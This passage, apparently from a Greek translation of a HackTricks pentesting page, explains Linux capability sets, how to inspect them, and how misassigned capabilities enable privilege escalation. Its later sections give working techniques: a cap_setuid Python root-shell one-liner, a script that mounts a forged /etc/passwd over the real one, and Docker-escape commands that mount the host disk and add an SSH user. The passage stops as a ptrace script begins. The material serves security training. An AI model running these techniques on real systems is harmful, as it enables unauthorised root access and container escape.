# <span class="translation-source-anchor" id="linux-capabilities"></span>Δυνατότητες Linux

{{#include ../../banners/hacktricks-training.md}}

Οι δυνατότητες του Linux **διαιρούν τα δικαιώματα root σε μικρότερες, διακριτές μονάδες**, επιτρέποντας στις διεργασίες να διαθέτουν ένα υποσύνολο δικαιωμάτων. Έτσι ελαχιστοποιούνται οι κίνδυνοι, καθώς δεν παραχωρούνται άσκοπα πλήρη δικαιώματα root.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="the-problem"></span>Το πρόβλημα:

- Οι απλοί χρήστες έχουν περιορισμένα δικαιώματα για λειτουργίες όπως το άνοιγμα ακατέργαστων υποδοχών (raw sockets) ή η σύνδεση σε θύρες Internet κάτω από την 1024. Οι δυνατότητες μπορούν να παραχωρήσουν μόνο τα απαιτούμενα δικαιώματα για τη συγκεκριμένη λειτουργία, αντί για πλήρη δικαιώματα root.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-sets"></span>Σύνολα δυνατοτήτων:

Το Linux εκθέτει αυτά τα σύνολα δυνατοτήτων ανά νήμα και ο πυρήνας εφαρμόζει τους περιορισμούς τους όταν μια διεργασία αλλάζει διαπιστευτήρια ή εκτελεί ένα αρχείο.<sup>[[14]](#references)</sup>

1. **Κληρονομημένο (CapInh)**:

   - **Σκοπός**: Προσδιορίζει τις δυνατότητες που μπορούν να συνεισφέρουν στο επιτρεπόμενο σύνολο μετά την `execve()`, όταν το εκτελούμενο αρχείο έχει αντίστοιχες κληρονομήσιμες δυνατότητες αρχείου.
   - **Λειτουργία**: Το κληρονομήσιμο σύνολο του νήματος διατηρείται κατά την `execve()`· από μόνο του, όμως, δεν ενεργοποιεί αυτές τις δυνατότητες.
   - **Περιορισμοί**: Η προσθήκη μιας δυνατότητας σε αυτό το σύνολο περιορίζεται από τα επιτρεπόμενα σύνολα και τα σύνολα ορίων.<sup>[[14]](#references)</sup>

2. **Ενεργό (CapEff)**:

   - **Σκοπός**: Αντιπροσωπεύει τις πραγματικές δυνατότητες που χρησιμοποιεί μια διεργασία κάθε στιγμή.
   - **Λειτουργία**: Είναι το σύνολο δυνατοτήτων που ελέγχει ο πυρήνας για να παραχωρήσει άδεια εκτέλεσης διάφορων λειτουργιών. Για τα αρχεία, αυτό το σύνολο μπορεί να είναι μια σημαία που υποδεικνύει αν οι επιτρεπόμενες δυνατότητες του αρχείου θα θεωρούνται ενεργές.
   - **Σημασία**: Το ενεργό σύνολο είναι κρίσιμο για τους άμεσους ελέγχους προνομίων, καθώς αποτελεί το ενεργό σύνολο δυνατοτήτων που μπορεί να χρησιμοποιήσει μια διεργασία.

3. **Επιτρεπόμενο (CapPrm)**:

   - **Σκοπός**: Καθορίζει το μέγιστο σύνολο δυνατοτήτων που μπορεί να διαθέτει μια διεργασία.
   - **Λειτουργία**: Μια διεργασία μπορεί να ενεργοποιήσει μια δυνατότητα από το επιτρεπόμενο σύνολο, μεταφέροντάς την στο ενεργό σύνολό της, ώστε να μπορεί να τη χρησιμοποιήσει. Μπορεί επίσης να αφαιρέσει δυνατότητες από το επιτρεπόμενο σύνολό της.
   - **Όριο**: Αν μια δυνατότητα αφαιρεθεί από αυτό το σύνολο, συνήθως δεν μπορεί να αποκατασταθεί χωρίς να εκτελεστεί ένα αρχείο που την παραχωρεί ή να πραγματοποιηθεί άλλη μετάβαση με προνόμια.<sup>[[14]](#references)</sup>

4. **Ορίων (CapBnd)**:

   - **Σκοπός**: Περιορίζει τις δυνατότητες που μπορεί να αποκτήσει μια διεργασία από ένα αρχείο κατά την `execve()`, καθώς και εκείνες που μπορεί να προσθέσει στο κληρονομήσιμο σύνολό της.
   - **Λειτουργία**: Το σύνολο κληρονομείται μέσω της `fork()` και διατηρείται μέσω της `execve()`· δυνατότητες μπορούν να αφαιρεθούν από αυτό όταν ο καλών διαθέτει `CAP_SETPCAP`.
   - **Περίπτωση χρήσης**: Η αφαίρεση περιττών δυνατοτήτων από αυτό το σύνολο περιορίζει τη μελλοντική απόκτηση προνομίων.<sup>[[14]](#references)</sup>

5. **Περιβάλλον (CapAmb)**:
   - **Σκοπός**: Επιτρέπει σε επιλεγμένες δυνατότητες να παραμένουν επιτρεπόμενες και ενεργές κατά την `execve()` ενός μη προνομιούχου προγράμματος.
   - **Λειτουργικότητα**: Οι ambient δυνατότητες προστίθενται στα νέα σύνολα επιτρεπόμενων και ενεργών δυνατοτήτων, όταν το εκτελούμενο αρχείο δεν είναι προνομιούχο.
   - **Περιορισμοί**: Μια δυνατότητα μπορεί να είναι ambient μόνο όσο περιλαμβάνεται τόσο στο σύνολο επιτρεπόμενων όσο και στο σύνολο κληρονομήσιμων δυνατοτήτων· η εκτέλεση αρχείου set-user-ID/set-group-ID ή αρχείου με δυνατότητες εκκαθαρίζει το σύνολο ambient δυνατοτήτων.<sup>[[8]](#references)[[9]](#references)[[14]](#references)</sup>

## <span class="translation-source-anchor" id="processes--binaries-capabilities"></span>Δυνατότητες διεργασιών και δυαδικών αρχείων

### <span class="translation-source-anchor" id="processes-capabilities"></span>Δυνατότητες διεργασιών

Για να δείτε τις δυνατότητες μιας συγκεκριμένης διεργασίας, χρησιμοποιήστε το αρχείο **status** στον κατάλογο /proc. Επειδή παρέχει περισσότερες λεπτομέρειες, ας περιοριστούμε μόνο στις πληροφορίες που σχετίζονται με τις δυνατότητες του Linux.\
Σημειώστε ότι για όλες τις διεργασίες που εκτελούνται, οι πληροφορίες δυνατοτήτων διατηρούνται ανά νήμα, ενώ οι δυνατότητες αρχείων αποθηκεύονται στα εκτεταμένα γνωρίσματα `security.capability`.<sup>[[14]](#references)[[15]](#references)</sup>

Μπορείτε να βρείτε τις ορισμένες δυνατότητες στο /usr/include/linux/capability.h

Μπορείτε να βρείτε τις δυνατότητες της τρέχουσας διεργασίας με την εντολή `cat /proc/self/status` ή με το `capsh --print`, και τις δυνατότητες άλλων διεργασιών στο `/proc/<pid>/status`.<sup>[[15]](#references)[[26]](#references)</sup>

```bash
cat /proc/1234/status | grep Cap
cat /proc/$$/status | grep Cap #This will print the capabilities of the current process
```

Στα περισσότερα συστήματα, αυτή η εντολή θα πρέπει να εμφανίζει πέντε γραμμές δυνατοτήτων.<sup>[[15]](#references)</sup>

- CapInh = Κληρονομημένες δυνατότητες
- CapPrm = Επιτρεπόμενες δυνατότητες
- CapEff = Ενεργές δυνατότητες
- CapBnd = Σύνολο ορίων
- CapAmb = Σύνολο ambient δυνατοτήτων

```bash
#These are the typical capabilities of a root owned process (all)
CapInh: 0000000000000000
CapPrm: 0000003fffffffff
CapEff: 0000003fffffffff
CapBnd: 0000003fffffffff
CapAmb: 0000000000000000
```

Αυτοί οι δεκαεξαδικοί αριθμοί δεν βγάζουν νόημα. Με το βοηθητικό πρόγραμμα `capsh`, μπορούμε να τους αποκωδικοποιήσουμε σε ονόματα δυνατοτήτων.<sup>[[26]](#references)</sup>

```bash
capsh --decode=0000003fffffffff
0x0000003fffffffff=cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,37
```

Ας ελέγξουμε τώρα τις **δυνατότητες** που χρησιμοποιεί το `ping`:

```bash
cat /proc/9491/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000000000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Αν και αυτό λειτουργεί, υπάρχει ένας ακόμη ευκολότερος τρόπος. Για να δείτε τις δυνατότητες μιας διεργασίας που εκτελείται, χρησιμοποιήστε το εργαλείο **getpcaps** ακολουθούμενο από το αναγνωριστικό διεργασίας (PID)· δέχεται επίσης λίστα αναγνωριστικών διεργασιών.<sup>[[22]](#references)</sup>

```bash
getpcaps 1234
```

Ας ελέγξουμε τις δυνατότητες του `tcpdump` αφού προσθέσουμε στο δυαδικό αρχείο τις `cap_net_admin` και `cap_net_raw`, ώστε να παρακολουθεί την κίνηση δικτύου (το `tcpdump` εκτελείται στη διεργασία 9562).<sup>[[22]](#references)[[25]](#references)</sup>

```bash
#The following command give tcpdump the needed capabilities to sniff traffic
$ setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump

$ getpcaps 9562
Capabilities for `9562': = cap_net_admin,cap_net_raw+ep

$ cat /proc/9562/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000003000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

$ capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Όπως βλέπετε, οι δυνατότητες συμφωνούν με τα αποτελέσματα των δύο τρόπων επιθεώρησης μιας διεργασίας. Το εργαλείο `getpcaps` χρησιμοποιεί το libcap για να αναζητήσει τις δυνατότητες μιας διεργασίας-στόχου και να τις εμφανίσει σε μορφή κειμένου· δέχεται ένα ή περισσότερα PID.<sup>[[22]](#references)</sup>

### <span class="translation-source-anchor" id="binaries-capabilities"></span>Δυνατότητες δυαδικών αρχείων

Τα δυαδικά αρχεία μπορούν να έχουν δυνατότητες αρχείων, οι οποίες εφαρμόζονται κατά την εκτέλεσή τους. Για παράδειγμα, ένα δυαδικό αρχείο `ping` μπορεί να διαθέτει τη δυνατότητα `cap_net_raw`.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/ping
/usr/bin/ping = cap_net_raw+ep
```

Μπορείτε να **αναζητήσετε δυαδικά αρχεία με δυνατότητες** χρησιμοποιώντας την εντολή `getcap -r`.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="dropping-capabilities-with-capsh"></span>Αφαίρεση δυνατοτήτων με το capsh

Αν αφαιρέσουμε το `CAP_NET_RAW` από το ισχύον σύνολο ορίων, ένα πρόγραμμα που χρειάζεται αυτήν τη δυνατότητα δεν θα πρέπει πλέον να μπορεί να τη χρησιμοποιήσει.<sup>[[26]](#references)</sup>

```bash
capsh --drop=cap_net_raw --print -- -c "tcpdump"
```

Εκτός από την ίδια την έξοδο του _capsh_ , και η ίδια η εντολή _tcpdump_ θα πρέπει επίσης να εμφανίσει σφάλμα.

> /bin/bash: /usr/sbin/tcpdump: Δεν επιτρέπεται η λειτουργία

Το σφάλμα δείχνει ότι το `tcpdump` δεν μπορεί να εκτελεστεί με την ζητούμενη δυνατότητα αρχείου, αφού αφαιρέθηκε το `CAP_NET_RAW` από το σύνολο ορίων.

### <span class="translation-source-anchor" id="remove-capabilities"></span>Αφαίρεση δυνατοτήτων

Μπορείτε να αφαιρέσετε τις δυνατότητες ενός αρχείου με την εντολή `setcap -r`.<sup>[[25]](#references)</sup>

```bash
setcap -r </path/to/binary>
```

## <span class="translation-source-anchor" id="user-capabilities"></span>Δυνατότητες χρήστη

Το Linux δεν αντιστοιχίζει δυνατότητες αρχείων απευθείας σε έναν χρήστη σύνδεσης, αλλά η μονάδα PAM `pam_cap` μπορεί να ορίσει κληρονομήσιμες δυνατότητες για πιστοποιημένες συνεδρίες χρησιμοποιώντας το `/etc/security/capability.conf`.<sup>[[16]](#references)</sup> Κάθε καταχώριση αντιστοιχίζει ονόματα ή αριθμούς δυνατοτήτων, διαχωρισμένα με κόμμα, σε ένα ή περισσότερα ονόματα χρηστών.<sup>[[17]](#references)</sup>
Παράδειγμα αρχείου:

```bash
# Simple
cap_sys_ptrace               developer
cap_net_raw                  user1

# Multiple capablities
cap_net_admin,cap_net_raw    jrnetadmin
# Identical, but with numeric values
12,13                        jrnetadmin

# Combining names and numerics
cap_sys_admin,22,25          jrsysadmin
```

## <span class="translation-source-anchor" id="environment-capabilities"></span>Δυνατότητες περιβάλλοντος

Η μεταγλώττιση του παρακάτω προγράμματος επιτρέπει την **εκκίνηση ενός κελύφους bash μέσα σε περιβάλλον που παρέχει δυνατότητες**.<sup>[[14]](#references)</sup>

```c:ambient.c
/*
 * Test program for the ambient capabilities
 *
 * compile using:
 * gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
 * Set effective, inherited and permitted capabilities to the compiled binary
 * sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
 *
 * To get a shell with additional caps that can be inherited do:
 *
 * ./ambient /bin/bash
 */

#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <sys/prctl.h>
#include <linux/capability.h>
#include <cap-ng.h>

static void set_ambient_cap(int cap) {
  int rc;
  capng_get_caps_process();
  rc = capng_update(CAPNG_ADD, CAPNG_INHERITABLE, cap);
  if (rc) {
    printf("Cannot add inheritable cap\n");
    exit(2);
  }
  capng_apply(CAPNG_SELECT_CAPS);
  /* Note the two 0s at the end. Kernel checks for these */
  if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, cap, 0, 0)) {
    perror("Cannot set cap");
    exit(1);
  }
}
void usage(const char * me) {
  printf("Usage: %s [-c caps] new-program new-args\n", me);
  exit(1);
}
int default_caplist[] = {
  CAP_NET_RAW,
  CAP_NET_ADMIN,
  CAP_SYS_NICE,
  -1
};
int * get_caplist(const char * arg) {
  int i = 1;
  int * list = NULL;
  char * dup = strdup(arg), * tok;
  for (tok = strtok(dup, ","); tok; tok = strtok(NULL, ",")) {
    list = realloc(list, (i + 1) * sizeof(int));
    if (!list) {
      perror("out of memory");
      exit(1);
    }
    list[i - 1] = atoi(tok);
    list[i] = -1;
    i++;
  }
  return list;
}
int main(int argc, char ** argv) {
  int rc, i, gotcaps = 0;
  int * caplist = NULL;
  int index = 1; // argv index for cmd to start
  if (argc < 2)
    usage(argv[0]);
  if (strcmp(argv[1], "-c") == 0) {
    if (argc <= 3) {
      usage(argv[0]);
    }
    caplist = get_caplist(argv[2]);
    index = 3;
  }
  if (!caplist) {
    caplist = (int * ) default_caplist;
  }
  for (i = 0; caplist[i] != -1; i++) {
    printf("adding %d to ambient list\n", caplist[i]);
    set_ambient_cap(caplist[i]);
  }
  printf("Ambient forking shell\n");
  if (execv(argv[index], argv + index))
    perror("Cannot exec");
  return 0;
}
```

```bash
gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
./ambient /bin/bash
```

Μέσα στο **bash που εκτελείται από το μεταγλωττισμένο δυαδικό αρχείο ambient**, μπορείτε να παρατηρήσετε τις **νέες δυνατότητες** (ένας συνηθισμένος χρήστης δεν θα έχει καμία δυνατότητα στην ενότητα «current»).<sup>[[14]](#references)</sup>

```bash
capsh --print
Current: = cap_net_admin,cap_net_raw,cap_sys_nice+eip
```

> [!CAUTION]
> Μπορείτε να **προσθέσετε μόνο δυνατότητες που υπάρχουν** τόσο στο σύνολο επιτρεπόμενων δυνατοτήτων όσο και στο σύνολο κληρονομήσιμων δυνατοτήτων.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-awarecapability-dumb-binaries"></span>Δυαδικά αρχεία με επίγνωση δυνατοτήτων / χωρίς επίγνωση δυνατοτήτων

Ένα δυαδικό αρχείο χωρίς επίγνωση δυνατοτήτων είναι ένα πρόγραμμα με δυνατότητες αρχείου που δεν χρησιμοποιεί το libcap για τη διαχείρισή τους. Αν έχει οριστεί το ενεργό bit του αρχείου, ο πυρήνας ενεργοποιεί τις επιτρεπόμενες δυνατότητες του αρχείου στο ενεργό σύνολο της διεργασίας· η εκτέλεση μπορεί να αποτύχει αν η διεργασία δεν απέκτησε όλες τις επιτρεπόμενες δυνατότητες.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="service-capabilities"></span>Δυνατότητες υπηρεσιών

Μια υπηρεσία συστήματος που εκτελείται ως root μπορεί να διατηρεί ευρείες δυνατότητες, εκτός αν το περιβάλλον εκτέλεσής της τις περιορίζει. Σε μια μονάδα systemd, το `User=` επιλέγει τον χρήστη της υπηρεσίας και το `AmbientCapabilities=` προσθέτει τις καθορισμένες δυνατότητες στο ambient σύνολο της διεργασίας που εκτελείται.<sup>[[18]](#references)</sup>

```bash
[Service]
User=bob
AmbientCapabilities=CAP_NET_BIND_SERVICE
```

## <span class="translation-source-anchor" id="capabilities-in-docker-containers"></span>Δυνατότητες σε κοντέινερ Docker

Το Docker εκκινεί τα κοντέινερ με ένα προεπιλεγμένο σύνολο δυνατοτήτων, το οποίο μπορεί να τροποποιηθεί με τις επιλογές `--cap-add` και `--cap-drop`· ένα παράδειγμα κοντέινερ μπορεί να ελεγχθεί με το `amicontained`.<sup>[[19]](#references)[[24]](#references)</sup>

```bash
docker run --rm -it  r.j3ss.co/amicontained bash
Capabilities:
	BOUNDING -> chown dac_override fowner fsetid kill setgid setuid setpcap net_bind_service net_raw sys_chroot mknod audit_write setfcap

# Add a capabilities
docker run --rm -it --cap-add=SYS_ADMIN r.j3ss.co/amicontained bash

# Add all capabilities
docker run --rm -it --cap-add=ALL r.j3ss.co/amicontained bash

# Remove all and add only one
docker run --rm -it  --cap-drop=ALL --cap-add=SYS_PTRACE r.j3ss.co/amicontained bash
```

## <span class="translation-source-anchor" id="privesccontainer-escape"></span>Κλιμάκωση προνομίων / Διαφυγή από κοντέινερ

Οι δυνατότητες είναι χρήσιμες όταν **θέλετε να περιορίσετε τις δικές σας διεργασίες μετά την εκτέλεση προνομιούχων λειτουργιών** (π.χ. μετά τη ρύθμιση του chroot και τη σύνδεση σε μια υποδοχή). Ωστόσο, μπορούν να αξιοποιηθούν καταχρηστικά αν τους περάσουν κακόβουλες εντολές ή ορίσματα, τα οποία στη συνέχεια εκτελούνται ως root.<sup>[[2]](#references)</sup>

Μπορείτε να επιβάλετε δυνατότητες αρχείου σε προγράμματα με την εντολή `setcap` και να τις αναζητήσετε με την εντολή `getcap`.<sup>[[23]](#references)[[25]](#references)</sup>

```bash
#Set Capability
setcap cap_net_raw+ep /sbin/ping

#Get Capability
getcap /sbin/ping
/sbin/ping = cap_net_raw+ep
```

Για κείμενο δυνατοτήτων αρχείου, το `+ep` προσθέτει την καθορισμένη δυνατότητα στα σύνολα effective και permitted· το `-` αφαιρεί τις επιλεγμένες σημαίες.<sup>[[21]](#references)</sup>

Για να εντοπίσετε προγράμματα σε ένα σύστημα ή φάκελο που έχουν δυνατότητες, χρησιμοποιήστε το `getcap -r`.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="exploitation-example"></span>Παράδειγμα εκμετάλλευσης

Στο ακόλουθο παράδειγμα, το δυαδικό αρχείο `/usr/bin/python2.6` εντοπίζεται ως ευάλωτο σε κλιμάκωση προνομίων:

```bash
setcap cap_setuid+ep /usr/bin/python2.7
/usr/bin/python2.7 = cap_setuid+ep

#Exploit
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash");'
```

Οι **δυνατότητες** που χρειάζεται το `tcpdump` για να **μπορεί οποιοσδήποτε χρήστης να καταγράφει πακέτα**:

```bash
setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump
getcap /usr/sbin/tcpdump
/usr/sbin/tcpdump = cap_net_admin,cap_net_raw+eip
```

### <span class="translation-source-anchor" id="the-special-case-of-an-omitted-capability-name"></span>Η ειδική περίπτωση όπου παραλείπεται το όνομα δυνατότητας

Στη μορφή κειμένου του libcap, όταν η εντολή `getcap myelf` αναφέρει `myelf =ep`, σημαίνει ότι **όλες οι δυνατότητες** έχουν οριστεί ως effective και permitted, με την επιφύλαξη του συνόλου ορίων, του χώρου ονομάτων χρήστη και άλλων περιορισμών εκτέλεσης της διεργασίας. Το κενό σύνολο δυνατοτήτων αρχείου είναι `myelf =` (χωρίς `e` ή `p`)· διαφέρει από ένα αρχείο χωρίς χαρακτηριστικό δυνατοτήτων. Ένα αρχείο `=ep` δεν αλλάζει από μόνο του το UID της διεργασίας σε root, αλλά ένα πρόγραμμα που μπορεί να χρησιμοποιήσει το `CAP_DAC_READ_SEARCH` ή το `CAP_DAC_OVERRIDE` ενδέχεται να μπορεί να διαβάσει αρχεία στα οποία κανονικά δεν θα είχε πρόσβαση με το Unix UID του. Επιβεβαιώστε τη λειτουργία αρχείου, τον χώρο ονομάτων και τις ενεργές δυνατότητες του πραγματικού εκτελέσιμου αρχείου, προτού θεωρήσετε τις επιλογές εισόδου του ως προνομιακή διαδρομή ανάγνωσης αρχείων. Δείτε τη [μορφή κειμένου δυνατοτήτων](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html) και τη [συμπεριφορά κενής τιμής](https://man7.org/linux/man-pages/man8/getcap.8.html) του libcap.<sup>[[14]](#references)</sup>

## CAP_SYS_ADMIN

Η **[`CAP_SYS_ADMIN`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** είναι μια ιδιαίτερα ισχυρή δυνατότητα του Linux, που συχνά θεωρείται σχεδόν ισοδύναμη με πρόσβαση root λόγω των εκτεταμένων **διαχειριστικών προνομίων** της, όπως η προσάρτηση συσκευών ή ο χειρισμός λειτουργιών του πυρήνα. Αν και είναι απαραίτητη για κοντέινερ που προσομοιώνουν ολόκληρα συστήματα, η **`CAP_SYS_ADMIN` συνεπάγεται σημαντικές προκλήσεις ασφαλείας**, ιδίως σε περιβάλλοντα με κοντέινερ, λόγω της πιθανότητας κλιμάκωσης προνομίων και παραβίασης του συστήματος. Επομένως, η χρήση της απαιτεί αυστηρές αξιολογήσεις ασφάλειας και προσεκτική διαχείριση, με σαφή προτίμηση στην αφαίρεση αυτής της δυνατότητας από κοντέινερ ειδικά για εφαρμογές, ώστε να τηρείται η **αρχή των ελάχιστων προνομίων** και να ελαχιστοποιείται η επιφάνεια επίθεσης.<sup>[[14]](#references)</sup>

Για μεταβάσεις χώρων ονομάτων, έχει σημασία το πεδίο εφαρμογής: η `setns()` ελέγχει την `CAP_SYS_ADMIN` σε σχέση με τον χώρο ονομάτων χρήστη στον οποίο ανήκει ο προορισμός. Η είσοδος σε χώρο ονομάτων προσάρτησης απαιτεί επίσης `CAP_SYS_CHROOT` στον χώρο ονομάτων χρήστη του καλούντος. Επομένως, μια δυνατότητα που υπάρχει μόνο μέσα σε έναν ιδιωτικό, αναχαρτογραφημένο χώρο ονομάτων χρήστη δεν παρέχει αυθαίρετη είσοδο στους αρχικούς χώρους ονομάτων του κεντρικού υπολογιστή.<sup>[[14]](#references)</sup>

**Παράδειγμα με δυαδικό αρχείο**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_admin+ep
```

Χρησιμοποιώντας Python, μπορείτε να προσαρτήσετε ένα τροποποιημένο αρχείο _passwd_ πάνω από το πραγματικό αρχείο _passwd_ :

```bash
cp /etc/passwd ./ #Create a copy of the passwd file
openssl passwd -1 -salt abc password #Get hash of "password"
vim ./passwd #Change roots passwords of the fake passwd file
```

Και τέλος, **προσαρτήστε** το τροποποιημένο αρχείο `passwd` στο `/etc/passwd`:

```python
from ctypes import *
libc = CDLL("libc.so.6")
libc.mount.argtypes = (c_char_p, c_char_p, c_char_p, c_ulong, c_char_p)
MS_BIND = 4096
source = b"/path/to/fake/passwd"
target = b"/etc/passwd"
filesystemtype = b"none"
options = b"rw"
mountflags = MS_BIND
libc.mount(source, target, filesystemtype, mountflags, options)
```

Και θα μπορείτε να **χρησιμοποιήσετε το `su` ως root** με τον κωδικό πρόσβασης "password".

**Παράδειγμα με περιβάλλον (διαφυγή από Docker)**

Μπορείτε να ελέγξετε τις ενεργοποιημένες δυνατότητες μέσα στο κοντέινερ Docker χρησιμοποιώντας:

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Στην προηγούμενη έξοδο μπορείτε να δείτε ότι η δυνατότητα SYS_ADMIN είναι ενεργοποιημένη.<sup>[[14]](#references)</sup>

- **Προσάρτηση**

Με κατάλληλη πρόσβαση σε συσκευές και χώρους ονομάτων, αυτό μπορεί να επιτρέψει σε ένα κοντέινερ Docker να **προσαρτήσει έναν δίσκο του κεντρικού υπολογιστή και να αποκτήσει πρόσβαση στα περιεχόμενά του**. Ο κόμβος συσκευής πρέπει να αντιστοιχεί σε πραγματική συσκευή του κεντρικού υπολογιστή, η ομάδα cgroup συσκευών πρέπει να επιτρέπει την πρόσβαση σε αυτήν και η προσάρτηση συστήματος αρχείων βάσει μπλοκ απαιτεί `CAP_SYS_ADMIN` στον αρχικό χώρο ονομάτων χρήστη.<sup>[[14]](#references)</sup>

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/sda1 # Replace with the validated filesystem partition or LV.
mkdir -p /mnt/host
mount -o ro "${node_root_device}" /mnt/host
cat /mnt/host/etc/hostname
umount /mnt/host
```

- **Πλήρης πρόσβαση**

Με την προηγούμενη μέθοδο καταφέραμε να αποκτήσουμε πρόσβαση σε έναν δίσκο του κεντρικού υπολογιστή.\
Αν ο κεντρικός υπολογιστής εκτελεί διακομιστή **ssh** , θα μπορούσατε να **δημιουργήσετε έναν χρήστη μέσα στον προσαρτημένο δίσκο** και να αποκτήσετε πρόσβαση μέσω SSH.<sup>[[14]](#references)</sup>

```bash
#Like in the example before, the first step is to mount the docker host disk
node_root_device=/dev/sda1
mount "${node_root_device}" /mnt/host

#Then, search for open ports inside the docker host
nc -v -n -w2 -z 172.17.0.1 1-65535
(UNKNOWN) [172.17.0.1] 2222 (?) open

#Finally, create a new user inside the docker host and use it to access via SSH
chroot /mnt/host adduser john
ssh john@172.17.0.1 -p 2222
```

Οι άμεσες αναγνώσεις και εγγραφές στο `/mnt/host` συνιστούν ήδη πρόσβαση στο σύστημα αρχείων του κεντρικού υπολογιστή. Η τελική εντολή `chroot` είναι απλώς μια διευκόλυνση για τις διαδρομές και απαιτεί επιπλέον `CAP_SYS_CHROOT`· δεν είναι το βήμα που προκαλεί τη διαφυγή.

## CAP_SYS_PTRACE

Με `CAP_SYS_PTRACE`, μια διεργασία μπορεί να ανιχνεύει και να επιθεωρεί άλλες διεργασίες που είναι ορατές στον χώρο ονομάτων PID της. Για στόχευση διεργασιών του κεντρικού υπολογιστή από κοντέινερ Docker, μοιραστείτε τον χώρο ονομάτων PID του κεντρικού υπολογιστή με `--pid=host` (ή συνδεθείτε σε έναν χώρο ονομάτων που περιέχει τη διεργασία-στόχο).<sup>[[14]](#references)[[20]](#references)</sup>

Η δυνατότητα **[`CAP_SYS_PTRACE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** παρέχει τη δυνατότητα χρήσης λειτουργιών αποσφαλμάτωσης και ανίχνευσης κλήσεων συστήματος που προσφέρονται από το `ptrace(2)` και κλήσεων σύνδεσης μεταξύ μνημών, όπως οι `process_vm_readv(2)` και `process_vm_writev(2)`. Παρότι είναι ισχυρό εργαλείο για διαγνωστικούς σκοπούς και σκοπούς παρακολούθησης, αν η δυνατότητα `CAP_SYS_PTRACE` είναι ενεργοποιημένη χωρίς περιοριστικά μέτρα, όπως ένα φίλτρο seccomp για το `ptrace(2)`, μπορεί να υπονομεύσει σημαντικά την ασφάλεια του συστήματος. Συγκεκριμένα, μπορεί να χρησιμοποιηθεί για την παράκαμψη άλλων περιορισμών ασφαλείας, ιδίως εκείνων που επιβάλλονται από το seccomp, όπως δείχνουν [αποδείξεις εγκυρότητας (PoC) όπως αυτή](https://gist.github.com/thejh/8346f47e359adecd1d53).<sup>[[10]](#references)</sup>

**Παράδειγμα με δυαδικό αρχείο (python)**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_ptrace+ep
```

```python
import ctypes
import sys
import struct
# Macros defined in <sys/ptrace.h>
# https://code.woboq.org/qt5/include/sys/ptrace.h.html
PTRACE_POKETEXT = 4
PTRACE_GETREGS = 12
PTRACE_SETREGS = 13
PTRACE_ATTACH = 16
PTRACE_DETACH = 17
# Structure defined in <sys/user.h>
